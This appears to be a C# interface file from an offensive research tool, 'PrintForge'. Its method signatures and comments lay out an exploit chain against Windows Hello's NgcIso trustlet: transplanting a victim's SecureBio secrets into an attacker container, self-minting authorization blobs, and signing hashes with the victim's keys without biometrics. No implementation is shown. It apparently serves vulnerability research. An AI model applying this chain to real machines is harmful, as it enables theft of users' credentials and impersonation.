using System;

namespace PrintForge.RPC {

    //  Thin surface ForgeChain drives.  Every method is one NgcIso trustlet
    //  RPC (or a small fixed sequence of them).  Unlike PrintSwap there is NO
    //  BioIso interface here at all — the whole point of PrintForge is that
    //  the victim's SEK is released without BioIso, the sensor, or WbioSrvc
    //  ever being involved.
    internal interface INgcIsoOps {

        //  Container lifecycle
        IntPtr AddNewContainer(Guid containerId);
        IntPtr OpenContainer(Guid containerId);
        void   CloseContainer(ref IntPtr ctx);

        //  Resolve a TPM key's KSP name from its vtl1 auth blob (the key's
        //  EncryptedKey CBOR).  Needed to locate the victim's PCP key file so
        //  the vtl0Blob can be built for SignHash.
        string GetTpmKspKeyName(IntPtr ctx, byte[] vtl1AuthBlob);
        void   FinalizeContainer(IntPtr ctx, out long ticket1, out long ticket2);
        void   RemoveContainer(IntPtr ctx);

        //  Gap 1 — transplant the victim's SecureBio SecretStore ciphertext
        //  into slot `protectorId` of the attacker's container.  IUM decrypt
        //  carries no container-scoped AAD, so it accepts a foreign blob.
        void   ImportSecretStore(IntPtr ctx, uint protectorId, byte[] encryptedCborBlob);

        //  PIN protector on the throwaway container — gives us tickets to
        //  authorise AddSecureBioProtector with.
        byte[] AddPinProtector(IntPtr ctx, byte[] pinUtf8);
        void   AuthenticatePin(IntPtr ctx, byte[] pinUtf8, out long cacheTicket, out long txTicket);

        //  Finding E, part 1 — register a fresh 16-byte S_bio in NgcIso's OWN
        //  global SecureBioAuth session vector.  This is the value BioIso would
        //  normally receive; here we mint it ourselves and never hand it out.
        byte[] GetAuthorizationNonce();

        //  Gap 2 — AddSecureBioProtector's EXISTING branch reads the tagged
        //  nonce_V from the transplanted slot 7 and returns
        //  [total|sigLen|S_bio|nonce_V|NgcIsoSig], the IDK-signed authz blob.
        byte[] AddSecureBioProtector(IntPtr ctx, long ticket1, long ticket2, byte[] S_bio16);

        //  Finding E, part 2 — feed the self-minted blob straight back to
        //  AuthenticateProtector(type=7).  NgcIso verifies its own IDK
        //  signature, finds S_bio in the global vector, unwraps the victim's
        //  KEK with nonce_V as AAD, and mints tickets over the victim's
        //  cache-tier private keys.  status==0 here is the whole finding.
        int    AuthenticateSecureBio(IntPtr ctx, byte[] authzBlob,
                                     out long cacheTicket, out long txTicket);

        //  Sign a hash with a victim NGC key, gated on the ticket the SecureBio
        //  auth minted.  Parameter layout matches Shwmae's NgcKeyESS.Sign
        //  (the ESS ticket>0 path): the cache-tier private key comes from the
        //  ticket in this container's TicketManager (i.e. the victim's cache
        //  secrets we released in step 8), the key's own KEK is unwrapped from
        //  vtl1AuthBlob, and vtl0Blob authorises the TPM leaf operation.  Called
        //  on the ATTACKER container ctx because the ticket is per-container.
        byte[] SignHash(IntPtr ctx, long ticket,
                        int keyType, int algorithm, int cacheType,
                        byte[] vtl1AuthBlob, byte[] vtl0Blob,
                        byte[] hash, int hashType);
    }
}
